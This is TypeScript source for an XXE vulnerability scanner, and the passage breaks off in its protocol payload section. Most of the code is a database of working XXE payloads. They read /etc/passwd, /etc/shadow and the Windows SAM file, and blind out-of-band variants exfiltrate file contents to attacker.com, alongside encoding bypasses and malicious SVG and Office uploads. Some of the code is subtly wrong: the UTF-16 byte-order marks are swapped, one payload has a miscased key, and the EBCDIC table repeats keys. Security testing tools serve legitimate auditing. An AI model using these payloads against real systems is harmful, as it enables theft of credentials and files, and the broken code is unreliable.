/**
 * XML External Entity (XXE) Vulnerability Scanner
 * 
 * A comprehensive security scanner for detecting XXE vulnerabilities including:
 * - Basic XXE (File Read)
 * - Parameter Entity XXE
 * - Blind XXE (OOB - Out of Band)
 * - UTF-7/UTF-16/ISO-2022-JP/EBCDIC encoded XXE
 * - Multiple attack vectors (Content-Type, file upload, SOAP, SVG, etc.)
 * - DoS detection (Billion laughs, entity expansion)
 * 
 * Features:
 * - 50+ XXE payload templates
 * - Multiple XML content-type handling
 * - Entity expansion DoS detection with timeout
 * - File content pattern matching
 * - Error-based XXE detection
 * - Safe payload limits to prevent actual DoS during testing
 * 
 * @author Enterprise Security Audit Platform
 * @version 1.0.0
 */

import { serve } from "bun";

// ============================================================================
// Types & Interfaces
// ============================================================================

/**
 * XXE payload type classification
 */
export enum XXEPayloadType {
  BASIC_FILE_READ = 'basic_file_read',
  PARAMETER_ENTITY = 'parameter_entity',
  BLIND_OOB_HTTP = 'blind_oob_http',
  BLIND_OOB_DNS = 'blind_oob_dns',
  BLIND_OOB_FTP = 'blind_oob_ftp',
  UTF7_ENCODED = 'utf7_encoded',
  UTF16_ENCODED = 'utf16_encoded',
  ISO2022JP_ENCODED = 'iso2022jp_encoded',
  EBCDIC_ENCODED = 'ebcdic_encoded',
  CONTENT_TYPE_XML = 'content_type_xml',
  CONTENT_TYPE_TEXT_XML = 'content_type_text_xml',
  CONTENT_TYPE_MODIFIED = 'content_type_modified',
  FILE_UPLOAD_SVG = 'file_upload_svg',
  FILE_UPLOAD_DOCX = 'file_upload_docx',
  FILE_UPLOAD_XLSX = 'file_upload_xlsx',
  SOAP_ENVELOPE = 'soap_envelope',
  ATOM_FEED = 'atom_feed',
  RSS_FEED = 'rss_feed',
  PDF_UPLOAD = 'pdf_upload',
  DOS_BILLION_LAUGHS = 'dos_billion_laugh',
  DOS_YAML_BOMB = 'dos_yaml_bomb',
  DOS_ENTITY_EXPANSION = 'dos_entity_expansion',
  ERROR_BASED = 'error_based',
  EXTERNAL_DTD = 'external_dtd',
  CDATA_INJECTION = 'cdata_injection',
  COMMENT_BASED = 'comment_based',
  PROCESSING_INSTRUCTION = 'processing_instruction'
}

/**
 * Content-Type variations for XXE testing
 */
export enum ContentType {
  APPLICATION_XML = 'application/xml',
  TEXT_XML = 'text/xml',
  APPLICATION_ATOM_XML = 'application/atom+xml',
  APPLICATION_RSS_XML = 'application/rss+xml',
  IMAGE_SVG_XML = 'image/svg+xml',
  APPLICATION_SOAP_XML = 'application/soap+xml',
  APPLICATION_XHTML_XML = 'application/xhtml+xml',
  TEXT_HTML = 'text/html',
  APPLICATION_JSON = 'application/json',
  MULTIPART_FORM_DATA = 'multipart/form-data',
  APPLICATION_OCTET_STREAM = 'application/octet-stream'
}

/**
 * Vulnerability severity levels
 */
export enum Severity {
  CRITICAL = 'critical',
  HIGH = 'high',
  MEDIUM = 'medium',
  LOW = 'low',
  INFO = 'info'
}

/**
 * Target operating system for file paths
 */
export enum TargetOS {
  UNIX = 'unix',
  WINDOWS = 'windows',
  BOTH = 'both'
}

/**
 * Result of a single XXE payload test
 */
export interface XXEPayloadResult {
  payloadType: XXEPayloadType;
  payload: string;
  contentType: ContentType;
  vulnerable: boolean;
  confidence: number; // 0.0 to 1.0
  evidence?: string;
  responseCode?: number;
  responseSize?: number;
  responseTime?: number;
  matchedPattern?: string;
  oobTriggered?: boolean;
  oobUrl?: string;
}

/**
 * Complete XXE scan results
 */
export interface XXEScanResult {
  target: string;
  timestamp: string;
  totalPayloadsTested: number;
  vulnerabilitiesFound: number;
  results: XXEPayloadResult[];
  summary: XXEScanSummary;
  detectedOS: TargetOS;
}

/**
 * Scan summary statistics
 */
export interface XXEScanSummary {
  byPayloadType: Record<XXEPayloadType, { tested: number; found: number }>;
  bySeverity: Record<Severity, number>;
  topVulnerabilities: XXEPayloadResult[];
  scanDuration: number;
  dosVulnerabilities: XXEPayloadResult[];
}

/**
 * Scanner configuration options
 */
export interface XXEScannerConfig {
  targetUrl: string;
  method?: 'GET' | 'POST' | 'PUT';
  headers?: Record<string, string>;
  timeout?: number;
  concurrency?: number;
  targetOS?: TargetOS;
  includePayloadTypes?: XXEPayloadType[];
  excludePayloadTypes?: XXEPayloadType[];
  oobCallbackUrl?: string; // For blind XXE testing
  oobCallbackDomain?: string; // For DNS OOB testing
  enableDosTesting?: boolean; // Enable DoS payload testing (use carefully!)
  maxEntityExpansion?: number; // Limit entity expansion for safety
  customTargetFiles?: string[]; // Additional files to test
  followRedirects?: boolean;
}

/**
 * Detected vulnerability information
 */
export interface XXEVulnerability {
  id: string;
  type: string;
  severity: Severity;
  title: string;
  description: string;
  payload: string;
  contentType: ContentType;
  evidence: string;
  confidence: number;
  remediation: string;
  cveReferences: string[];
  owaspCategory: string;
  impact: {
    dataExposure: boolean;
    dosPossible: boolean;
    sstiPossible: boolean;
    ssrfPossible: boolean;
  };
}

// ============================================================================
// Payload Database (50+ Templates)
// ============================================================================

/**
 * Comprehensive XXE payload database organized by type
 */
class XXEPayloadDatabase {
  private payloads: Map<XXEPayloadType, { xml: string; contentType: ContentType }[]> = new Map();
  
  // Common target files for testing
  private unixTargets: string[] = [
    '/etc/passwd',
    '/etc/shadow',
    '/etc/hostname',
    '/etc/hosts',
    '/etc/resolv.conf',
    '/etc/issue',
    '/proc/self/environ',
    '/proc/version',
  ];

  private windowsTargets: string[] = [
    'C:\\Windows\\System32\\drivers\\etc\\hosts',
    'C:\\Windows\\win.ini',
    'C:\\boot.ini',
    'C:\\Windows\\System32\\config\\SAM',
  ];

  constructor() {
    this.initializePayloads();
  }

  /**
   * Initialize all payload types
   */
  private initializePayloads(): void {
    this.initBasicFileRead();
    this.initParameterEntity();
    this.initBlindOOB();
    this.initEncodedPayloads();
    this.initContentTypeVariations();
    this.initFileUploadPayloads();
    this.initProtocolPayloads();
    this.initDosPayloads();
    this.initErrorBasedPayloads();
    this.initAdvancedPayloads();
  }

  /**
   * Generate basic XXE payload template
   */
  private basicXXETemplate(entityName: string, filePath: string): string {
    return `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY ${entityName} SYSTEM "file://${filePath}">]>
<foo>&${entityName};</foo>`;
  }

  /**
   * Basic File Read payloads
   */
  private initBasicFileRead(): void {
    const payloads: { xml: string; contentType: ContentType }[] = [];

    // Standard basic XXE payloads with different entity names and targets
    const entityNames = ['xxe', 'file', 'data', 'contents', 'test', 'payload', 'exfil', 'read'];
    
    // Unix targets
    for (const target of this.unixTargets.slice(0, 4)) {
      for (const name of entityNames.slice(0, 3)) {
        payloads.push({
          xml: this.basicXXETemplate(name, target),
          contentType: ContentType.APPLICATION_XML,
        });
      }
    }

    // Windows targets
    for (const target of this.windowsTargets.slice(0, 3)) {
      for (const name of entityNames.slice(0, 2)) {
        payloads.push({
          xml: this.basicXXETemplate(name, target),
          contentType: ContentType.APPLICATION_XML,
        });
      }
    }

    // Variations in DOCTYPE declaration style
    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root><data>&xxe;</data></root>`,
      contentType: ContentType.APPLICATION_XML,
    });

    payloads.push({
      xml: `<?xml version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE vuln [
  <!ENTITY % xxe SYSTEM "file:///etc/passwd">
  %xxe;
]>
<vuln/>`,
      contentType: ContentType.TEXT_XML,
    });

    // Root element variations
    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE test [<!ENTITY f SYSTEM "file:///etc/passwd">]>
<test>&f;</test>`,
      contentType: ContentType.APPLICATION_XML,
    });

    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE data [<!ENTITY xxe SYSTEM "file:///etc/hosts">]>
<data>&xxe;</data>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // With CDATA wrapper
    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo><![CDATA[&xxe;]]></foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // Nested element
    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE html [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<html><body><p>&xxe;</p></body></html>`,
      contentType: ContentType.APPLICATION_XHTML_XML,
    });

    // Attribute value injection
    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo attr="&xxe;"></foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // Comment-based extraction
    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo><!-- &xxe; --></foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // Processing instruction target
    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo><?target &xxe;?></foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    this.payloads.set(XXEPayloadType.BASIC_FILE_READ, payloads);
  }

  /**
   * Parameter Entity payloads (for more advanced attacks)
   */
  private initParameterEntity(): void {
    const payloads: { xml: string; contentType: ContentType }[] = [];

    // Standard parameter entity
    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "file:///etc/passwd">
  %xxe;
]>
<foo></foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // Parameter entity with evaluation
    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % dtd SYSTEM "file:///etc/passwd">
  %dtd;
]>
<foo>test</foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // Nested parameter entities (common bypass technique)
    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'file:///etc/passwd'>">
  %eval;
  %exfil;
]>
<foo>&exfil;</foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // Classic parameter entity attack pattern
    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file://nonexistent/%xxe;'>">
  %eval;
  %error;
]>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // Parameter entity with external DTD reference
    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % ext SYSTEM "http://evil.com/evil.dtd">
  %ext;
]>
<foo>&exfil;</foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // General entity + parameter entity combination
    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % dtd "<!ENTITY &#x25; content SYSTEM 'file:///etc/passwd'>">
  %dtd;
]>
<foo>&content;</foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // Multi-step parameter entity
    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % a SYSTEM "file:///etc/passwd">
  <!ENTITY % b "<!ENTITY &#x25; c SYSTEM 'file:///etc/hosts'>">
  %b;
  %c;
]>
<foo></foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // Parameter entity for Windows
    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % win SYSTEM "file:///C:/Windows/win.ini">
  %win;
]>
<foo></foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // Parameter entity with base64 encoding attempt
    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % data SYSTEM "php://filter/read=convert.base64-encode/resource=/etc/passwd">
  %data;
]>
<foo></foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    this.payloads.set(XXEPayloadType.PARAMETER_ENTITY, payloads);
  }

  /**
   * Blind XXE (Out-of-Band) payloads
   */
  private initBlindOOB(): void {
    const payloads: { xml: string; contentType: ContentType }[] = [];
    const callbackUrl = 'http://attacker.com/callback';
    const callbackDomain = 'unique-id.attacker.com';

    // HTTP OOB - Basic
    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "${callbackUrl}?data=exfiltrated">]>
<foo>&xxe;</foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // HTTP OOB - With file read
    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % dtd "<!ENTITY &#x25; exfil SYSTEM '${callbackUrl}?%file;'>">
  %dtd;
  %exfil;
]>
<foo></foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // HTTP OOB - Direct parameter entity
    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "${callbackUrl}"> %xxe;]>
<foo>test</foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // DNS OOB - Subdomain based
    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://${callbackDomain}/">]>
<foo>&xxe;</foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // DNS OOB - Unique per request
    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://${Date.now()}.${callbackDomain}/">]>
<foo>&xxe;</foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // FTP OOB
    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "ftp://attacker.com:21/test">]>
<foo>&xxe;</foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // FTP OOB - With credentials
    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "ftp://user:pass@attacker.com:21/file">]>
<foo>&xxe;</foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // HTTP OOB - Different ports
    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://attacker.com:8888/">]>
<foo>&xxe;</foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // HTTP OOB - HTTPS variant
    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "https://attacker.com/callback">]>
<foo>&xxe;</foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // Combined file exfiltration via HTTP
    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % dtd "<!ENTITY &#x25; send SYSTEM 'http://attacker.com/?x=%file;'>">
  %dtd;
  %send;
]>
<foo></foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // SMB OOB (Windows specific)
    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "\\\\attacker.com\\share\\file">]>
<foo>&xxe;</foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // NetDoc OOB (Java specific)
    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "netdoc:///etc/passwd">]>
<foo>&xxe;</foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    this.payloads.set(XXEPayloadType.BLIND_OOB_HTTP, payloads);
    this.payloads.set(XXEPayloadType.BLIND_OOB_DNS, []);
    this.payloads.set(XXEPayloadType.BLIND_OOB_FTP, []);
  }

  /**
   * Encoded XXE payloads (UTF-7, UTF-16, etc.)
   */
  private initEncodedPayloads(): void {
    const payloadsUtf7: { xml: string; contentType: ContentType }[] = [];
    const payloadsUtf16: { xml: string; contentType: ContentType }[] = [];
    const payloadsIso: { xml: string; contentType: ContentType }[] = [];
    const payloadsEbcdic: { xml: string; contentType: ContentType }[] = [];

    // UTF-7 encoded XXE
    // +ADw-!DOCTYPE foo +AFs-+ADw-!ENTITY xxe SYSTEM +ACI-file:///etc/passwd+ACI-+AD4-+AF0-+AD4-
    payloadsUtf7.push({
      xml: '+ADw-?xml version="1.0"?+AD4-+ADw-!DOCTYPE foo +AFs-+ADw-!ENTITY xxe SYSTEM +ACI-file:///etc/passwd+ACI-+AD4-+AF0-+AD4-+ADw-foo+AD4-+ACY-xxe;+ADw-/foo+AD4-',
      contentType: ContentType.APPLICATION_XML,
    });

    payloadsUtf7.push({
      xml: '+ADw-!DOCTYPE html +AFs-+ADw-!ENTITY xxe SYSTEM +ACI-file:///etc/passwd+ACI-+AD4-+AF0-+AD4-+ADw-html+AD4-+ACY-xxe;+ADw-/html+AD4-',
      contentType: ContentType.TEXT_HTML,
    });

    // UTF-16 BE (Big Endian) encoded XXE
    const utf16beXml = String.fromCharCode(0xFEFF) + 
      '<?xml version="1.0"?>\n' +
      '<!DOCTYPE foo [\n' +
      '  <!ENTITY xxe SYSTEM "file:///etc/passwd">\n' +
      ']>\n' +
      '<foo>&xxe;</foo>'.split('').map(c => 
        c.charCodeAt(0).toString(16).padStart(4, '0')
      ).join('');

    payloadsUtf16.push({
      xml: this.toUtf16BE('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>'),
      contentType: ContentType.APPLICATION_XML,
    });

    payloadsUtf16.push({
      xml: this.toUtf16LE('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>'),
      contentType: ContentType.APPLICATION_XML,
    });

    // UTF-16 without BOM
    payloadsUtf16.push({
      xml: this.toUtf16BE('<?xml version="1.0" encoding="UTF-16"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>', false),
      contentType: ContentType.APPLICATION_XML,
    });

    // ISO-2022-JP/JIS encoded XXE
    payloadsIso.push({
      xml: "\x1B$B" + "<?xml version='1.0'?>\x1B(B" + "\x1B$B" + "<!DOCTYPE foo [\x1B(B" + "\x1B$B" + "<!ENTITY xxe SYSTEM 'file:///etc/passwd'>\x1B(B" + "\x1B$B]>\x1B(B" + "\x1B$B<foo>&xxe;</foo>\x1B(B",
      contentType: ContentType.APPLICATION_XML,
    });

    // EBCDIC encoded XXE (CP037)
    payloadsEbcdic.push({
      xml: this.toEBCDIC('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>'),
      contentType: ContentType.APPLICATION_XML,
    });

    this.payloads.set(XXEPayloadType.UTF7_ENCODED, payloadsUtf7);
    this.payloads.set(XXEPayloadType.UTF16_ENCODED, payloadsUtf16);
    this.payloads.set(XXEPayloadType.ISO2022JP_ENCODED, payloadsIso);
    this.payloads.set(XXEPayloadType.EBCDIC_ENCODED, payloadsEbcdic);
  }

  /**
   * Convert string to UTF-16 Big Endian
   */
  private toUtf16BE(str: string, includeBOM: boolean = true): string {
    let result = includeBOM ? '\xFF\xFE' : '';
    for (let i = 0; i < str.length; i++) {
      const code = str.charCodeAt(i);
      result += String.fromCharCode((code >> 8) & 0xFF);
      result += String.fromCharCode(code & 0xFF);
    }
    return result;
  }

  /**
   * Convert string to UTF-16 Little Endian
   */
  private toUtf16LE(str: string): string {
    let result = '\xFE\xFF'; // BOM for LE
    for (let i = 0; i < str.length; i++) {
      const code = str.charCodeAt(i);
      result += String.fromCharCode(code & 0xFF);
      result += String.fromCharCode((code >> 8) & 0xFF);
    }
    return result;
  }

  /**
   * Convert string to EBCDIC CP037
   */
  private toEBCDIC(str: string): string {
    // ASCII to EBCDIC CP037 mapping (partial)
    const asciiToEbcdic: Record<number, number> = {
      0x00: 0x00, 0x01: 0x01, 0x02: 0x02, 0x03: 0x03, 0x04: 0x37, 0x05: 0x2D,
      0x06: 0x2E, 0x07: 0x2F, 0x08: 0x16, 0x09: 0x05, 0x0A: 0x25, 0x0B: 0x0B,
      0x0C: 0x0C, 0x0D: 0x0D, 0x0E: 0x0E, 0x0F: 0x0F, 0x10: 0x10, 0x11: 0x11,
      0x12: 0x12, 0x13: 0x13, 0x14: 0x3C, 0x15: 0x3D, 0x16: 0x32, 0x17: 0x26,
      0x18: 0x18, 0x19: 0x19, 0x1A: 0x3F, 0x1B: 0x27, 0x1C: 0x22, 0x1D: 0x1D,
      0x1E: 0x35, 0x1F: 0x1F, 0x20: 0x40, 0x21: 0x5A, 0x22: 0x7F, 0x23: 0x7B,
      0x24: 0x5B, 0x25: 0x6C, 0x26: 0x50, 0x27: 0x7D, 0x28: 0x4D, 0x29: 0x5D,
      0x2A: 0x5C, 0x2B: 0x4E, 0x2C: 0x6B, 0x2D: 0x60, 0x2E: 0x4B, 0x2F: 0x61,
      0x30: 0xF0, 0x31: 0xF1, 0x32: 0xF2, 0x33: 0xF3, 0x34: 0xF4, 0x35: 0xF5,
      0x36: 0xF6, 0x37: 0xF7, 0x38: 0xF8, 0x39: 0xF9, 0x3A: 0x7A, 0x3B: 0x5E,
      0x3C: 0x4C, 0x3D: 0x7E, 0x3E: 0x6E, 0x3F: 0x6F, 0x40: 0x7C, 0x41: 0xC1,
      0x42: 0xC2, 0x43: 0xC3, 0x44: 0xC4, 0x45: 0xC5, 0x46: 0xC6, 0x47: 0xC7,
      0x48: 0xC8, 0x49: 0xC9, 0x4A: 0xD1, 0x4B: 0xD2, 0x4C: 0xD3, 0x4D: 0xD4,
      0x4E: 0xD5, 0x4F: 0xD6, 0x50: 0xD7, 0x51: 0xD8, 0x52: 0xD9, 0x53: 0xE2,
      0x54: 0xE3, 0x55: 0xE4, 0x56: 0xE5, 0x57: 0xE6, 0x58: 0xE7, 0x59: 0xE8,
      0x5A: 0xE9, 0x5B: 0x4A, 0x5C: 0xE0, 0x5D: 0x5A, 0x5E: 0x5F, 0x5F: 0x6D,
      0x60: 0x79, 0x61: 0x81, 0x62: 0x82, 0x63: 0x83, 0x64: 0x84, 0x65: 0x85,
      0x66: 0x86, 0x67: 0x87, 0x68: 0x88, 0x69: 0x89, 0x6A: 0x91, 0x6B: 0x92,
      0x6C: 0x93, 0x6D: 0x94, 0x6E: 0x95, 0x6F: 0x96, 0x70: 0x97, 0x71: 0x98,
      0x72: 0x99, 0x73: 0xA2, 0x74: 0xA3, 0x75: 0xA4, 0x76: 0xA5, 0x77: 0xA6,
      0x78: 0xA7, 0x79: 0xA8, 0x7A: 0xA9, 0x7B: 0xC0, 0x7C: 0x6A, 0x7D: 0xD0,
      0x7E: 0xA1, 0x7F: 0x07, 0x3C: 0x4C, 0x3E: 0x6E, 0x2F: 0x61,
    };

    let result = '';
    for (let i = 0; i < str.length; i++) {
      const code = str.charCodeAt(i);
      result += String.fromCharCode(asciiToEbcdic[code] || code);
    }
    return result;
  }

  /**
   * Content-Type variation payloads
   */
  private initContentTypeVariations(): void {
    const payloadsAppXml: { xml: string; contentType: ContentType }[] = [];
    const payloadsTextXml: { xml: string; contentType: ContentType }[] = [];
    const payloadsModified: { xml: string; contentType: ContentType }[] = [];

    // application/xml variants
    payloadsAppXml.push({
      xml: '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
      contentType: ContentType.APPLICATION_XML,
    });
    payloadsAppXml.push({
      xml: '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
      ContentType: ContentType.APPLICATION_XML,
    });
    payloadsAppXml.push({
      xml: '<?xml version="1.0" encoding="ISO-8859-1"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
      contentType: ContentType.APPLICATION_XML,
    });

    // text/xml variants
    payloadsTextXml.push({
      xml: '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
      contentType: ContentType.TEXT_XML,
    });
    payloadsTextXml.push({
      xml: '<?xml version="1.0" encoding="US-ASCII"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
      contentType: ContentType.TEXT_XML,
    });

    // Modified content-type (JSON to XML, etc.)
    payloadsModified.push({
      xml: '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
      contentType: ContentType.APPLICATION_JSON,
    });
    payloadsModified.push({
      xml: '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
      contentType: ContentType.APPLICATION_OCTET_STREAM,
    });
    payloadsModified.push({
      xml: '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
      contentType: ContentType.TEXT_HTML,
    });
    payloadsModified.push({
      xml: '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
      contentType: ContentType.MULTIPART_FORM_DATA,
    });
    payloadsModified.push({
      xml: '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
      contentType: ContentType.APPLICATION_ATOM_XML as ContentType,
    });
    payloadsModified.push({
      xml: '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
      contentType: ContentType.APPLICATION_RSS_XML as ContentType,
    });

    this.payloads.set(XXEPayloadType.CONTENT_TYPE_XML, payloadsAppXml);
    this.payloads.set(XXEPayloadType.CONTENT_TYPE_TEXT_XML, payloadsTextXml);
    this.payloads.set(XXEPayloadType.CONTENT_TYPE_MODIFIED, payloadsModified);
  }

  /**
   * File upload based XXE payloads
   */
  private initFileUploadPayloads(): void {
    const svgPayloads: { xml: string; contentType: ContentType }[] = [];
    const docxPayloads: { xml: string; contentType: ContentType }[] = [];
    const xlsxPayloads: { xml: string; contentType: ContentType }[] = [];

    // SVG with XXE
    svgPayloads.push({
      xml: `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
  <text x="10" y="20">&xxe;</text>
</svg>`,
      contentType: ContentType.IMAGE_SVG_XML,
    });

    svgPayloads.push({
      xml: `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd"[
<!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<svg xmlns="http://www.w3.org/2000/svg">
  <rect width="100" height="100"/>
  <animate attributeName="fill" values="&xxe;"/>
</svg>`,
      contentType: ContentType.IMAGE_SVG_XML,
    });

    svgPayloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
  <!ENTITY xxe2 SYSTEM "file:///etc/hosts">
]>
<svg xmlns="http://www.w3.org/2000/svg">
  <title>&xxe;&xxe2;</title>
</svg>`,
      contentType: ContentType.IMAGE_SVG_XML,
    });

    // DOCX with XXE (simplified - would need actual ZIP structure)
    docxPayloads.push({
      xml: `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<?mso-application progid="Word.Document"?>
<w:wordDocument xmlns:w="http://schemas.microsoft.com/office/word/2003/wordml"
  xmlns:v="urn:schemas-microsoft-com:vml"
  xmlns:w10="urn:schemas-microsoft-com:office:word"
  xmlns:sl="http://schemas.microsoft.com/schemaLibrary/2003/core"
  xmlns:aml="http://schemas.microsoft.com/aml/2001/core"
  xmlns:wx="http://schemas.microsoft.com/office/word/2003/auxHint"
  xmlns:o="urn:schemas-microsoft-com:office:office"
  xmlns:dt="uuid:C2F41010-65B3-11d1-A29F-00AA00C14882"
  w:macrosPresent="no" w:embeddedObjPresent="no" w:ocxPresent="no" xml:space="preserve">
  <!DOCTYPE wordDocument [
    <!ENTITY xxe SYSTEM "file:///etc/passwd">
  ]>
  <w:body>
    <w:p>
      <w:r>
        <w:t>&xxe;</w:t>
      </w:r>
    </w:p>
  </w:body>
</w:wordDocument>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // XLSX with XXE (simplified)
    xlsxPayloads.push({
      xml: `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<?mso-application progid="Excel.Sheet"?>
<Workbook xmlns="urn:schemas-microsoft-com:office:spreadsheet"
 xmlns:ss="urn:schemas-microsoft-com:office:spreadsheet">
  <!DOCTYPE Workbook [
    <!ENTITY xxe SYSTEM "file:///etc/passwd">
  ]>
  <Worksheet ss:Name="Sheet1">
    <Table>
      <Row>
        <Cell><Data ss:Type="String">&xxe;</Data></Cell>
      </Row>
    </Table>
  </Worksheet>
</Workbook>`,
      contentType: ContentType.APPLICATION_XML,
    });

    this.payloads.set(XXEPayloadType.FILE_UPLOAD_SVG, svgPayloads);
    this.payloads.set(XXEPayloadType.FILE_UPLOAD_DOCX, docxPayloads);
    this.payloads.set(XXEPayloadType.FILE_UPLOAD_XLSX, xlsxPayloads);
  }

  /**
   * Protocol-specific payloads (SOAP, Atom, RSS)
   */
  private initProtocolPayloads(): void {
    const soapPayloads: { xml: string; contentType: ContentType }[] = [];
